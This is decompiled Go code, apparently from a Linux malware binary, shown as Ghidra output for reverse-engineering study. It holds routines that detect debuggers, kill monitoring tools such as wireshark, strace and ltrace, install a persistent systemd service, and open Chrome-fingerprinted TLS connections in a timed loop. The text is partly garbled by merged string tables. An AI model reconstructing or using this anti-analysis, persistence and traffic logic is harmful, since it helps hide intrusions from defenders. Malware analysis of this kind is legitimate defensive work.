        ~r0_08.ext = (int64)in_stack_fffffffffffffee8.str;
        ~r0_08.loc = (time_Location *)in_stack_fffffffffffffee8.len;
        ~r0_08.wall = (uint64)in_stack_fffffffffffffee0;
        time_Time_Add(t_01,10000000000,~r0_08);
        (**(code **)(c_itab + 0x38))();
        if (bust_len != 0) {
          math_rand_Uint32((uint32)puVar6);
          local_60 = (undefined *)CONCAT44(uVar10,uVar9);
          _uStack_58 = CONCAT44(uVar12,uVar11);
          runtime_convT32((uint32)puVar6,typ);
          local_60 = &DAT_00a49528;
          a_00.len = (int)in_stack_fffffffffffffed0;
          a_00.array = (interface___ *)in_stack_fffffffffffffec8;
          a_00.cap._0_1_ = in_stack_fffffffffffffed8;
          a_00.cap._1_7_ = in_stack_fffffffffffffed9;
          format_00.len = 1;
          format_00.str = &DAT_00000001;
          ~r0_14.len = (int)&local_60;
          ~r0_14.str = extraout_RDX_07;
          fmt_Sprintf(format_00,a_00,~r0_14);
          ~r0_05.len._0_1_ = in_stack_fffffffffffffed8;
          ~r0_05.str = in_stack_fffffffffffffed0;
          ~r0_05.len._1_7_ = in_stack_fffffffffffffed9;
          s_01.len = (int)extraout_RAX_10;
          s_01.str = (uint8 *)0x7;
          puVar6 = (uint8 *)0x7;
          old.len = (int)&DAT_00736920;
          old.str = extraout_RDX_08;
          new.len = 1;
          new.str = &DAT_00000004;
          typ = extraout_RAX_10;
          strings_Replace(s_01,old,new,(int)in_stack_fffffffffffffec8,~r0_05);
        }
        ~r0_04.len = (int)in_stack_fffffffffffffed0;
        ~r0_04.array = (uint8 *)in_stack_fffffffffffffec8;
        ~r0_04.cap._0_1_ = in_stack_fffffffffffffed8;
        ~r0_04.cap._1_7_ = in_stack_fffffffffffffed9;
        s.len = 0x1d8;
        s.str = (uint8 *)typ;
        c = (github_com_refraction_networking_utls_UConn *)reqPrefix_len;
        runtime_stringtoslicebyte((runtime_tmpBuf *)puVar6,s,~r0_04);
        (**(code **)(c_itab + 0x50))();
        puVar6 = local_b8;
        if (extraout_RAX_11 != 0) break;
        puVar6 = local_b8 + 1;
      }
      if (9 < (long)puVar6) {
        runtime_makeslice((internal_abi_Type *)c,(int)typ,(ulong)n & 0xff,(void *)0x2000);
        lVar7 = 0;
        local_20 = extraout_RAX_12;
        while ((lVar1 = local_20, lVar7 < 10 && ((**(code **)(c_itab + 0x28))(0x2000), lVar1 == 0)))
        {
          lVar7 = lVar7 + 1;
        }
      }
      (**(code **)(c_itab + 0x18))();
      time_Sleep(10000000);
    }
    raw_data = (uint8 *)0x3;
    runtime_newobject((internal_abi_Type *)c,typ);
    (extraout_RAX_04->HandshakeState).MasterSecret.cap = (int)puStack0000000000000010;
    local_18 = extraout_RAX_04;
    if (runtime_writeBarrier._0_4_ != 0) {
      runtime_gcWriteBarrier1();
      in_R11->Extensions_Append_ALPN = (float64)pgStack0000000000000008;
      local_18 = extraout_RAX_05;
    }
    (local_18->HandshakeState).MasterSecret.len = (int)pgStack0000000000000008;
    *(undefined1 *)&(local_18->HandshakeState).State12.FinishedHash.Client.data = 1;
    runtime_mallocgcSmallScanNoHeaderSC2
              ((uintptr)c,typ,SUB81(pgStack0000000000000008,0),&DAT_00000001);
    (extraout_RAX_06->conn).data = (void *)0x8;
    config = (github_com_refraction_networking_utls_Config *)0x736d30;
    (extraout_RAX_06->conn).tab = (internal_abi_ITab *)0x736d30;
    (local_18->HandshakeState).ServerHello =
         (github_com_refraction_networking_utls_PubServerHelloMsg *)&DAT_00000001;
    (local_18->HandshakeState).Hello =
         (github_com_refraction_networking_utls_PubClientHelloMsg *)&DAT_00000001;
    pgVar3 = extraout_RAX_06;
    if (runtime_writeBarrier._0_4_ != 0) {
      runtime_gcWriteBarrier2();
      in_R11->Extensions_Append_ALPN = (float64)extraout_RAX_07;
      in_R11->TLSVersMax_Set_VersionTLS13 = (float64)extraout_RDX_05;
      pgVar3 = extraout_RAX_07;
      config = extraout_RDX_05;
    }
    (local_18->HandshakeState).C = pgVar3;
    clientHelloID.Client.len = (int)in_stack_fffffffffffffed0;
    clientHelloID.Client.str = (uint8 *)in_stack_fffffffffffffec8;
    clientHelloID.Version.str._0_1_ = in_stack_fffffffffffffed8;
    clientHelloID.Version.str._1_7_ = in_stack_fffffffffffffed9;
    clientHelloID.Version.len = (int)in_stack_fffffffffffffee0;
    clientHelloID.Seed =
         (github_com_refraction_networking_utls_PRNGSeed *)in_stack_fffffffffffffee8.str;
    clientHelloID.Weights =
         (github_com_refraction_networking_utls_Weights *)in_stack_fffffffffffffee8.len;
    conn.data = (void *)github_com_refraction_networking_utls_HelloChrome_Auto.Client.len;
    conn.tab = (internal_abi_ITab *)
               github_com_refraction_networking_utls_HelloChrome_Auto.Client.str;
    typ = (internal_abi_Type *)github_com_refraction_networking_utls_HelloChrome_Auto.Client.len;
    c = (github_com_refraction_networking_utls_UConn *)
        github_com_refraction_networking_utls_HelloChrome_Auto.Client.str;
    puVar6 = github_com_refraction_networking_utls_HelloChrome_Auto.Version.str;
    in_R11 = github_com_refraction_networking_utls_HelloChrome_Auto.Weights;
    github_com_refraction_networking_utls_UClient(conn,config,clientHelloID,local_18);
    ctx.data = extraout_RDX_06;
    ctx.tab = (internal_abi_ITab *)typ;
    ret.data = puVar6;
    ret.tab = (internal_abi_ITab *)&runtime_zerobase;
    local_68 = extraout_RAX_08;
    github_com_refraction_networking_utls___UConn__handshakeContext(c,ctx,ret);
    if (extraout_RAX_09 == 0) {
      ppuVar4 = &PTR_DAT_00a8ed38;
      goto LAB_006c35a1;
    }
    (*(code *)extraout_RAX_03[3])();
  } while( true );
}

// ---- main.sysProfile @ 006c3820 ----

void main_sysProfile(string ~r0)

{
  uint8 *extraout_RDX;
  void *x;
  uint8 *val;
  long unaff_R14;
  float64 in_XMM0_Qa;
  float64 extraout_XMM0_Qa;
  string format;
  string ~r0_00;
  __interface___ in_stack_ffffffffffffff90;
  undefined8 *local_38;
  undefined **ppuStack_30;
  undefined *local_28;
  undefined *local_18;
  
  x = (void *)~r0.len;
  val = ~r0.str;
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    in_XMM0_Qa = extraout_XMM0_Qa;
  }
  main_memoryGB(in_XMM0_Qa);
  local_38 = &DAT_00a493a8;
  ppuStack_30 = &PTR_s_amd64pkillstarttls__Early_s__sh2_00756920;
  runtime_convT64((uint64)val,x);
  local_28 = &DAT_00a495e8;
  runtime_convT64((uint64)val,x);
  local_18 = &DAT_00a49768;
  format.len = 3;
  format.str = (uint8 *)0x3;
  ~r0_00.len = (int)&local_38;
  ~r0_00.str = extraout_RDX;
  fmt_Sprintf(format,in_stack_ffffffffffffff90,~r0_00);
  return;
}

// ---- main.memoryGB @ 006c3900 ----

void main_memoryGB(float64 ~r0)

{
  long lVar1;
  char extraout_AL;
  long extraout_RAX;
  long extraout_RAX_00;
  long lVar2;
  long extraout_RAX_01;
  void *in_RCX;
  internal_abi_ITab *in_RDX;
  uint8 *extraout_RDX;
  internal_abi_ITab *extraout_RDX_00;
  long lVar3;
  uint8 *in_RSI;
  int iVar4;
  uint8 *in_RDI;
  uint8 *puVar5;
  int in_R8;
  undefined1 *puVar6;
  int in_R9;
  long unaff_R14;
  float64 ~r0_00;
  string name;
  string s;
  string s_00;
  error ~r1;
  string sep;
  string ~r0_01;
  error ~r1_00;
  __string in_stack_ffffffffffffffa8;
  int ln_len;
  uint8 *ln_ptr;
  int n;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    in_RDX = extraout_RDX_00;
  }
  name.len = (int)in_RSI;
  name.str = in_RDI;
  ~r1.data = in_RCX;
  ~r1.tab = in_RDX;
  os_ReadFile(name,(__uint8)in_stack_ffffffffffffffa8,~r1);
  if (in_RDI != (uint8 *)0x0) {
    return;
  }
  ~r0_01.len = in_R8;
  ~r0_01.str = &DAT_0000000d;
  runtime_slicebytetostring((runtime_tmpBuf *)0x0,in_RSI,n,~r0_01);
  iVar4 = 0;
  puVar6 = &DAT_ffffffffffffffff;
  puVar5 = &DAT_00000001;
  sep.len = (int)&DAT_00755928;
  sep.str = extraout_RDX;
  strings_genSplit((string)ZEXT816(1),sep,-1,in_R9,in_stack_ffffffffffffffa8);
  lVar2 = extraout_RAX_00;
  lVar3 = extraout_RAX;
  while( true ) {
    if (lVar3 < 1) {
      return;
    }
    lVar1 = *(long *)(lVar2 + 8);
    if (((8 < lVar1) && (runtime_memequal(), extraout_AL != '\0')) &&
       (s.len = iVar4, s.str = puVar5, strings_Fields(s,in_stack_ffffffffffffffa8), 1 < lVar1))
    break;
    lVar2 = lVar2 + 0x10;
    lVar3 = lVar3 + -1;
  }
  s_00.len = iVar4;
  s_00.str = puVar5;
  ~r1_00.data = puVar6;
  ~r1_00.tab = (internal_abi_ITab *)&DAT_00000040;
  strconv_ParseFloat(s_00,*(int *)(extraout_RAX_01 + 0x10),~r0_00,~r1_00);
  return;
}

// ---- main.releaseConn @ 006c3a20 ----

void main_releaseConn(net_Conn c)

{
  int iVar1;
  long in_RAX;
  int new;
  long unaff_R14;
  bool bVar2;
  long lStack0000000000000008;
  
  lStack0000000000000008 = in_RAX;
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
  }
  LOCK();
  bVar2 = main_poolMu.mu.state == 0;
  if (bVar2) {
    main_poolMu.mu.state = 1;
  }
  UNLOCK();
  if (!bVar2) {
    internal_sync___Mutex__lockSlow(&main_poolMu.mu);
  }
  runtime_mapdelete((internal_abi_MapType *)&DAT_00a2c290,(internal_runtime_maps_Map *)main_pool,
                    &stack0x00000008);
  LOCK();
  iVar1 = main_poolMu.mu.state + -1;
  UNLOCK();
  new = main_poolMu.mu.state + -1;
  main_poolMu.mu.state = iVar1;
  if (new != 0) {
    internal_sync___Mutex__unlockSlow(&main_poolMu.mu,new);
  }
  (**(code **)(lStack0000000000000008 + 0x18))();
  return;
}

// ---- main.debuggerPresent @ 006c3ae0 ----

void main_debuggerPresent(bool ~r0)

{
  void *in_RCX;
  internal_abi_ITab *in_RDX;
  uint8 *extraout_RDX_00;
  internal_abi_ITab *extraout_RDX_01;
  uint8 *in_RSI;
  undefined7 in_register_00000039;
  uint8 *puVar1;
  internal_abi_ITab *in_R8;
  void *in_R9;
  long unaff_R14;
  string name;
  string name_00;
  string s;
  io_fs_FileInfo ~r0_00;
  error ~r1;
  string substr;
  error ~r1_00;
  string ~r0_01;
  __uint8 in_stack_ffffffffffffffb8;
  ulong extraout_RDX;
  int n;
  
  puVar1 = (uint8 *)CONCAT71(in_register_00000039,~r0);
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    in_RDX = extraout_RDX_01;
  }
  name.len = (int)in_RSI;
  name.str = puVar1;
  ~r0_00.data = in_RCX;
  ~r0_00.tab = in_RDX;
  ~r1_00.data = in_R9;
  ~r1_00.tab = in_R8;
  os_Stat(name,~r0_00,~r1_00);
  if (in_RCX == (void *)0x0) {
    name_00.len = (int)in_RSI;
    name_00.str = puVar1;
    ~r1.data = (void *)0x0;
    ~r1.tab = (internal_abi_ITab *)extraout_RDX;
    os_ReadFile(name_00,in_stack_ffffffffffffffb8,~r1);
    if (puVar1 != (uint8 *)0x0) {
      return;
    }
    ~r0_01.len = (int)in_R8;
    ~r0_01.str = &DAT_00000011;
    runtime_slicebytetostring((runtime_tmpBuf *)0x0,in_RSI,n,~r0_01);
    s.len = (int)in_RSI;
    s.str = &DAT_0000000c;
    substr.len = (int)&DAT_0073811a;
    substr.str = extraout_RDX_00;
    internal_stringslite_Index(s,substr,(int)in_R8);
    return;
  }
  return;
}

// ---- main.stopMonitorTools @ 006c3b80 ----
void main_stopMonitorTools(void)

{
  long lVar1;
  void *extraout_RDX;
  internal_abi_ITab *piVar2;
  long unaff_R14;
  error ~r0;
  string name;
  __string in_stack_ffffffffffffff50;
  char *local_80;
  undefined8 local_78;
  undefined *local_70;
  undefined8 local_68;
  char *local_60;
  undefined8 local_58;
  char *local_50;
  undefined8 local_48;
  undefined *local_40;
  undefined8 local_38;
  undefined *local_30;
  undefined8 local_28;
  char *local_20;
  os_exec_Cmd *local_18;
  char **local_10;
  os_exec_Cmd *c;
  
  while (&local_30 <= *(undefined ***)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
  }
  local_78 = 9;
  local_80 = 
  "wiresharksystemctlQQBrowser%s %x %x\nHandshake%s %q: %sempty urlsucceededML-DSA-44ML-DSA-65ML-DSA-87MLKEM1024config_idKeyUsage(files,dnsdns,filesipv6-icmpattempts:fork/execcontinued#execwait/dev/nulltimerSendpollCachetypelinksprofBlockstackpoolhchanLeafwbufSpansxRegAllocspanSPMCsGC (idle)mSpanDeadinittracescavtracepanicwaitchan sendpreemptedcoroutinesignal 32signal 33signal 34signal 35signal 36signal 37signal 38signal 39signal 40signal 41signal 42signal 43signal 44signal 45signal 46signal 47signal 48signal 49signal 50signal 51signal 52signal 53signal 54signal 55signal 56signal 57signal 58signal 59signal 60signal 61signal 62signal 63signal 64copystackLINUX_2.6interfacefinalizer ms cpu,  (forced) wbuf1.n= wbuf2.n= s.limit= s.state= B work ( B exp.)  marked   unmarked in use)\n, size = bad prune, tail = newosprocrecover:  not in [ , goid= ctxt != 0, oldval=, newval= threads=: status= blocked= lockedg=atomicor8 runtime= sigcode= m->curg=(unknown)total < 0traceback (leaked)(durable)} stack=[ gp.goid= lockedm=ParseUintWednesdaySeptemberlocaltimed.nx != 0pclmulqdqinfo_hashin number of type BigEndianaddVW lensubVW lenunderflowPADDING_2PADDING_1TRANSFORMcomplex64invalid nreflect: funcargs(bad indirInterfacerwxrwxrwxInheritedinterruptbus error244140625ClassINETAuthorityquestions/cpu.max"
  ;
  local_68 = 7;
  local_70 = &DAT_00736927;
  local_58 = 6;
  local_60 = 
  "straceltraceenablerebootGolangChrome115_PQ120_PQSafariX25519%w%.0w%w: %sspdy/3spdy/2 bytesunusedactiveclosedCookiePragmasocks tlskexlengthkem_idML-DSA%s: %s, not StringFormat[]bytestringnetdnsdomaingophertelnetlisten.onionip+netsocketspliceacceptwaitidexec: sysmontimersefenceselectleakedstructGOROOTobject       next= jobs= goid sweep  B -> % util alloc free  span= prev= list=, i =  code= addr=], sp= m->p= p->m=SCHED  curg= ctxt: min=  max= bad ts(...)\n m=nil base SundayMondayFridayAugustminutesecondSHA-NIavx512popcntrdrandrdseedsecret into numberbrotlipsk_kecookiesha256sha512uint16uint32uint64chan<-<-chan ValueAcceptServerexpectCommonsocks5AES-NIrdtscp\\.//^\\STREEThangupkilledallow"
  ;
  local_48 = 6;
  local_50 = 
  "ltraceenablerebootGolangChrome115_PQ120_PQSafariX25519%w%.0w%w: %sspdy/3spdy/2 bytesunusedactiveclosedCookiePragmasocks tlskexlengthkem_idML-DSA%s: %s, not StringFormat[]bytestringnetdnsdomaingophertelnetlisten.onionip+netsocketspliceacceptwaitidexec: sysmontimersefenceselectleakedstructGOROOTobject       next= jobs= goid sweep  B -> % util alloc free  span= prev= list=, i =  code= addr=], sp= m->p= p->m=SCHED  curg= ctxt: min=  max= bad ts(...)\n m=nil base SundayMondayFridayAugustminutesecondSHA-NIavx512popcntrdrandrdseedsecret into numberbrotlipsk_kecookiesha256sha512uint16uint32uint64chan<-<-chan ValueAcceptServerexpectCommonsocks5AES-NIrdtscp\\.//^\\STREEThangupkilledallow"
  ;
  local_38 = 3;
  local_40 = &DAT_007360f1;
  local_10 = &local_80;
  for (lVar1 = 0; lVar1 < 5; lVar1 = lVar1 + 1) {
    local_20 = *local_10;
    local_18 = (os_exec_Cmd *)local_10[1];
    local_28 = 2;
    local_30 = &DAT_0073600f;
    name.len = 2;
    name.str = (uint8 *)0x2;
    piVar2 = (internal_abi_ITab *)0x2;
    c = (os_exec_Cmd *)0x2;
    os_exec_Command(name,in_stack_ffffffffffffff50,local_18);
    ~r0.data = extraout_RDX;
    ~r0.tab = piVar2;
    os_exec___Cmd__Run(c,~r0);
    local_10 = local_10 + 2;
  }
  return;
}

// ---- main.registerService @ 006c3ca0 ----
void main_registerService(void)

{
  __uint8 ~r0;
  __uint8 data;
  __string arg;
  __string arg_00;
  __string arg_01;
  string ~r0_00;
  uint8 *extraout_RAX;
  internal_abi_ITab *extraout_RAX_00;
  undefined *puVar1;
  io_fs_FileMode perm;
  int extraout_RDX;
  void *extraout_RDX_00;
  void *extraout_RDX_01;
  void *extraout_RDX_02;
  internal_abi_ITab *piVar3;
  runtime_tmpBuf *buf;
  long unaff_R14;
  string a0;
  string s;
  error ~r0_01;
  error ~r0_02;
  error ~r0_03;
  string name;
  string name_00;
  string name_01;
  string name_02;
  string a1;
  error ~r0_04;
  string in_stack_ffffffffffffff70;
  uint8 *in_stack_ffffffffffffff80;
  int in_stack_ffffffffffffff88;
  undefined8 local_10;
  uint8 *puVar2;
  os_exec_Cmd *poVar4;
  
  while (&local_10 <= *(undefined8 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
  }
  if (os_Args.len != 0) {
    buf = (runtime_tmpBuf *)(os_Args.array)->str;
    puVar2 = (uint8 *)(os_Args.array)->len;
    ~r0_00.len = in_stack_ffffffffffffff88;
    ~r0_00.str = in_stack_ffffffffffffff80;
    a0.len = (int)os_Args.array;
    a0.str = puVar2;
    a1.len = (int)&DAT_0074419e;
    a1.str = &DAT_0000006d;
    runtime_concatstring3(buf,a0,a1,in_stack_ffffffffffffff70,~r0_00);
    puVar1 = &DAT_0074fa72;
    ~r0.cap = (int)in_stack_ffffffffffffff80;
    ~r0.array = in_stack_ffffffffffffff70.str;
    ~r0.len = in_stack_ffffffffffffff70.len;
    s.len = extraout_RDX;
    s.str = puVar2;
    runtime_stringtoslicebyte(buf,s,~r0);
    data.cap = (int)in_stack_ffffffffffffff80;
    data.array = in_stack_ffffffffffffff70.str;
    data.len = in_stack_ffffffffffffff70.len;
    name.len = (int)puVar1;
    name.str = extraout_RAX;
    ~r0_04.data = (void *)0x1a4;
    ~r0_04.tab = extraout_RAX_00;
    os_WriteFile(name,data,perm,~r0_04);
    local_10 = 0xd;
    arg.cap = (int)in_stack_ffffffffffffff80;
    arg.array = (string *)in_stack_ffffffffffffff70.str;
    arg.len = in_stack_ffffffffffffff70.len;
    name_00.len = 1;
    name_00.str = &DAT_00000001;
    piVar3 = (internal_abi_ITab *)&DAT_00000001;
    poVar4 = (os_exec_Cmd *)&DAT_00000001;
    os_exec_Command(name_00,arg,(os_exec_Cmd *)0x7386a5);
    ~r0_01.data = extraout_RDX_00;
    ~r0_01.tab = piVar3;
    os_exec___Cmd__Run(poVar4,~r0_01);
    arg_00.cap = (int)in_stack_ffffffffffffff80;
    arg_00.array = (string *)in_stack_ffffffffffffff70.str;
    arg_00.len = in_stack_ffffffffffffff70.len;
    name_01.len = 2;
    name_01.str = (uint8 *)0x2;
    piVar3 = (internal_abi_ITab *)0x2;
    poVar4 = (os_exec_Cmd *)0x2;
    os_exec_Command(name_01,arg_00,(os_exec_Cmd *)0x73b2ff);
    ~r0_02.data = extraout_RDX_01;
    ~r0_02.tab = piVar3;
    os_exec___Cmd__Run(poVar4,~r0_02);
    arg_01.cap = (int)in_stack_ffffffffffffff80;
    arg_01.array = (string *)in_stack_ffffffffffffff70.str;
    arg_01.len = in_stack_ffffffffffffff70.len;
    name_02.len = 2;
    name_02.str = (uint8 *)0x2;
    piVar3 = (internal_abi_ITab *)0x2;
    poVar4 = (os_exec_Cmd *)0x2;
    os_exec_Command(name_02,arg_01,(os_exec_Cmd *)0x73b2ff);
    ~r0_03.data = extraout_RDX_02;
    ~r0_03.tab = piVar3;
    os_exec___Cmd__Run(poVar4,~r0_03);
    return;
  }
  runtime_panicBounds();
}

// ---- main.writeLog @ 006c3e20 ----

void main_writeLog(string tag,string msg)

{
  int in_RAX;
  undefined8 *puVar1;
  undefined4 extraout_var;
  undefined8 *extraout_RAX;
  undefined8 *extraout_RAX_00;
  undefined8 *extraout_RAX_01;
  undefined8 *extraout_RAX_02;
  undefined8 *extraout_RAX_03;
  undefined8 *extraout_RAX_04;
  undefined8 *extraout_RAX_05;
  undefined8 *extraout_RAX_06;
  undefined8 *extraout_RAX_07;
  undefined8 *extraout_RAX_08;
  undefined8 *extraout_RAX_09;
  undefined8 *extraout_RAX_10;
  undefined8 *extraout_RAX_11;
  undefined8 *extraout_RAX_12;
  undefined8 *puVar2;
  int iVar3;
  uint8 *extraout_RDX;
  undefined8 extraout_RDX_00;
  undefined8 extraout_RDX_01;
  undefined8 extraout_RDX_02;
  undefined8 extraout_RDX_03;
  undefined8 extraout_RDX_04;
  undefined8 extraout_RDX_05;
  undefined8 extraout_RDX_06;
  uint8 *extraout_RDX_07;
  internal_abi_MapType *unaff_RBX;
  internal_runtime_maps_Map *m;
  int iVar4;
  void *in_R8;
  undefined8 *in_R11;
  long unaff_R14;
  undefined8 in_XMM15_Qa;
  undefined8 in_XMM15_Qb;
  string layout;
  string val;
  string val_00;
  string val_01;
  string val_02;
  io_Writer w;
  string key;
  string key_00;
  string key_01;
  string key_02;
  string key_03;
  string key_04;
  string key_05;
  string key_06;
  string ~r0;
  string format;
  int iStack0000000000000008;
  internal_abi_MapType *piStack0000000000000010;
  int iStack0000000000000018;
  uint8 *puStack0000000000000020;
  __interface___ in_stack_fffffffffffffe28;
  error in_stack_fffffffffffffe40;
  int c_len;
  uint8 *c_ptr;
  undefined8 *local_180 [2];
  undefined8 *local_170;
  undefined8 *local_160;
  undefined1 auStack_158 [8];
  undefined8 *local_150;
  undefined8 local_140 [34];
  undefined8 uStack_30;
  undefined8 *local_28;
  uint8 *puVar5;
  
  iStack0000000000000018 = msg.len;
  m = (internal_runtime_maps_Map *)tag.len;
  puStack0000000000000020 = tag.str;
  iStack0000000000000008 = in_RAX;
  piStack0000000000000010 = unaff_RBX;
  while (auStack_158 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
  }
  iVar3 = 4;
  puVar2 = local_140;
  do {
    puVar1 = puVar2;
    *puVar1 = in_XMM15_Qa;
    puVar1[1] = in_XMM15_Qb;
    puVar1[2] = in_XMM15_Qa;
    puVar1[3] = in_XMM15_Qb;
    puVar1[4] = in_XMM15_Qa;
    puVar1[5] = in_XMM15_Qb;
    puVar1[6] = in_XMM15_Qa;
    puVar1[7] = in_XMM15_Qb;
    iVar3 = iVar3 + -1;
    puVar2 = puVar1 + 8;
  } while (iVar3 != 0);
  puVar1[7] = in_XMM15_Qa;
  puVar1[8] = in_XMM15_Qb;
  local_140[0] = 0x8080808080808080;
  local_28 = local_140;
  iVar3 = runtime_rand();
  uStack_30 = CONCAT44(extraout_var,iVar3);
  key.len = (int)
            "INITWARNEXEC%08xSTAT12.1Edge16.011.011.1ALPS1080Host&lt;&gt;idlePOSTEtagDatetrueicmpigmp \r\t\nftpshttppop3smtp) = dialreadfile on bindunixwaitopenstatsynclinkPWD=PATHallgallprootitabsbrkdead is LEAFheapbase at Has used of  <==GOGC] = s + ,r2= pc=: p=cas1cas2cas3cas4cas5cas6\n\tm= sp= sp: lr: fp= gp= mp=bad\n) m=AtoiJuneJuly as hour in /etcsha1AVX2avx2bmi1bmi2cx16ermssse3sse2boolcertzlibzstdocspX509NULLnull \t\r\nint8uintchanfunccallkind != FromhostdateX4_2xn--fsrmasn1quit3125bitsNameTypeetagfromvary,#=:linuxamd64pkillstarttls: Early%s-%sh2-16h2-15h2-14parse&amp;&#34;&#39;https%s %qclosesocks<nil>ECDSA%s@%sfalseErrorfilesimap2imap3imapspop3shostswritechdirlstatgetwdpipe2defersweeptestRtestWexecWhchanexecRschedsudogtimergscanmheaptracepanicsleepslicegcing MB,  got= ...\n objs max=scav  ptr ] = (trap:init  ms, fault and  tab= tag= top=[...], fp:MarchAprilmonthLocalSHA-1P-224P-256P-384P-521sse41sse42ssse3 via array (at int16int32int64uint8utf-8%s*%d:pathGreek1562578125ClassrangestraceltraceenablerebootGolangChrome115_PQ120_PQSafariX25519%w%.0w%w: %sspdy/3spdy/2 bytesunusedactiveclosedCookiePragmasocks tlskexlengthkem_idML-DSA%s: %s, not StringFormat[]bytestringnetdnsdomaingophertelnetlisten.onionip+netsocketspliceacceptwaitidexec: sysmontimersefenceselectleakedstructGOROOTobject       next= jobs= goid sweep  B -> % util alloc free  span= prev= list=, i =  code= addr=], sp= m->p= p->m=SCHED  curg= ctxt: min=  max= bad ts(...)\n m=nil base SundayMondayFridayAugustminutesecondSHA-NIavx512popcntrdrandrdseedsecret into numberbrotlipsk_kecookiesha256sha512uint16uint32uint64chan<-<-chan ValueAcceptServerexpectCommonsocks5AES-NIrdtscp\\.//^\\STREEThangupkilledallow"
  ;
  key.str = extraout_RDX;
  runtime_mapassign_faststr((internal_abi_MapType *)&DAT_00000004,m,key,in_R8);
  extraout_RAX[1] = 2;
  puVar2 = extraout_RAX;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier1();
    *in_R11 = extraout_RDX_00;
    puVar2 = extraout_RAX_00;
  }
  *puVar2 = 0x736011;
  key_00.len = (int)&DAT_007360e5;
  key_00.str = (uint8 *)((long)&DAT_00736010 + 1);
  runtime_mapassign_faststr((internal_abi_MapType *)0x3,m,key_00,in_R8);
  extraout_RAX_01[1] = 2;
  puVar2 = extraout_RAX_01;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier1();
    *in_R11 = extraout_RDX_01;
    puVar2 = extraout_RAX_02;
  }
  *puVar2 = 0x736013;
  key_01.len = (int)
               "EXEC%08xSTAT12.1Edge16.011.011.1ALPS1080Host&lt;&gt;idlePOSTEtagDatetrueicmpigmp \r\t\nftpshttppop3smtp) = dialreadfile on bindunixwaitopenstatsynclinkPWD=PATHallgallprootitabsbrkdead is LEAFheapbase at Has used of  <==GOGC] = s + ,r2= pc=: p=cas1cas2cas3cas4cas5cas6\n\tm= sp= sp: lr: fp= gp= mp=bad\n) m=AtoiJuneJuly as hour in /etcsha1AVX2avx2bmi1bmi2cx16ermssse3sse2boolcertzlibzstdocspX509NULLnull \t\r\nint8uintchanfunccallkind != FromhostdateX4_2xn--fsrmasn1quit3125bitsNameTypeetagfromvary,#=:linuxamd64pkillstarttls: Early%s-%sh2-16h2-15h2-14parse&amp;&#34;&#39;https%s %qclosesocks<nil>ECDSA%s@%sfalseErrorfilesimap2imap3imapspop3shostswritechdirlstatgetwdpipe2defersweeptestRtestWexecWhchanexecRschedsudogtimergscanmheaptracepanicsleepslicegcing MB,  got= ...\n objs max=scav  ptr ] = (trap:init  ms, fault and  tab= tag= top=[...], fp:MarchAprilmonthLocalSHA-1P-224P-256P-384P-521sse41sse42ssse3 via array (at int16int32int64uint8utf-8%s*%d:pathGreek1562578125ClassrangestraceltraceenablerebootGolangChrome115_PQ120_PQSafariX25519%w%.0w%w: %sspdy/3spdy/2 bytesunusedactiveclosedCookiePragmasocks tlskexlengthkem_idML-DSA%s: %s, not StringFormat[]bytestringnetdnsdomaingophertelnetlisten.onionip+netsocketspliceacceptwaitidexec: sysmontimersefenceselectleakedstructGOROOTobject       next= jobs= goid sweep  B -> % util alloc free  span= prev= list=, i =  code= addr=], sp= m->p= p->m=SCHED  curg= ctxt: min=  max= bad ts(...)\n m=nil base SundayMondayFridayAugustminutesecondSHA-NIavx512popcntrdrandrdseedsecret into numberbrotlipsk_kecookiesha256sha512uint16uint32uint64chan<-<-chan ValueAcceptServerexpectCommonsocks5AES-NIrdtscp\\.//^\\STREEThangupkilledallow"
  ;
  key_01.str = (uint8 *)((long)&DAT_00736010 + 3);
  runtime_mapassign_faststr((internal_abi_MapType *)&DAT_00000004,m,key_01,in_R8);
  extraout_RAX_03[1] = 2;
  puVar2 = extraout_RAX_03;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier1();
    *in_R11 = extraout_RDX_02;
    puVar2 = extraout_RAX_04;
  }
  *puVar2 = 0x736015;
  key_02.len = (int)
               "STAT12.1Edge16.011.011.1ALPS1080Host&lt;&gt;idlePOSTEtagDatetrueicmpigmp \r\t\nftpshttppop3smtp) = dialreadfile on bindunixwaitopenstatsynclinkPWD=PATHallgallprootitabsbrkdead is LEAFheapbase at Has used of  <==GOGC] = s + ,r2= pc=: p=cas1cas2cas3cas4cas5cas6\n\tm= sp= sp: lr: fp= gp= mp=bad\n) m=AtoiJuneJuly as hour in /etcsha1AVX2avx2bmi1bmi2cx16ermssse3sse2boolcertzlibzstdocspX509NULLnull \t\r\nint8uintchanfunccallkind != FromhostdateX4_2xn--fsrmasn1quit3125bitsNameTypeetagfromvary,#=:linuxamd64pkillstarttls: Early%s-%sh2-16h2-15h2-14parse&amp;&#34;&#39;https%s %qclosesocks<nil>ECDSA%s@%sfalseErrorfilesimap2imap3imapspop3shostswritechdirlstatgetwdpipe2defersweeptestRtestWexecWhchanexecRschedsudogtimergscanmheaptracepanicsleepslicegcing MB,  got= ...\n objs max=scav  ptr ] = (trap:init  ms, fault and  tab= tag= top=[...], fp:MarchAprilmonthLocalSHA-1P-224P-256P-384P-521sse41sse42ssse3 via array (at int16int32int64uint8utf-8%s*%d:pathGreek1562578125ClassrangestraceltraceenablerebootGolangChrome115_PQ120_PQSafariX25519%w%.0w%w: %sspdy/3spdy/2 bytesunusedactiveclosedCookiePragmasocks tlskexlengthkem_idML-DSA%s: %s, not StringFormat[]bytestringnetdnsdomaingophertelnetlisten.onionip+netsocketspliceacceptwaitidexec: sysmontimersefenceselectleakedstructGOROOTobject       next= jobs= goid sweep  B -> % util alloc free  span= prev= list=, i =  code= addr=], sp= m->p= p->m=SCHED  curg= ctxt: min=  max= bad ts(...)\n m=nil base 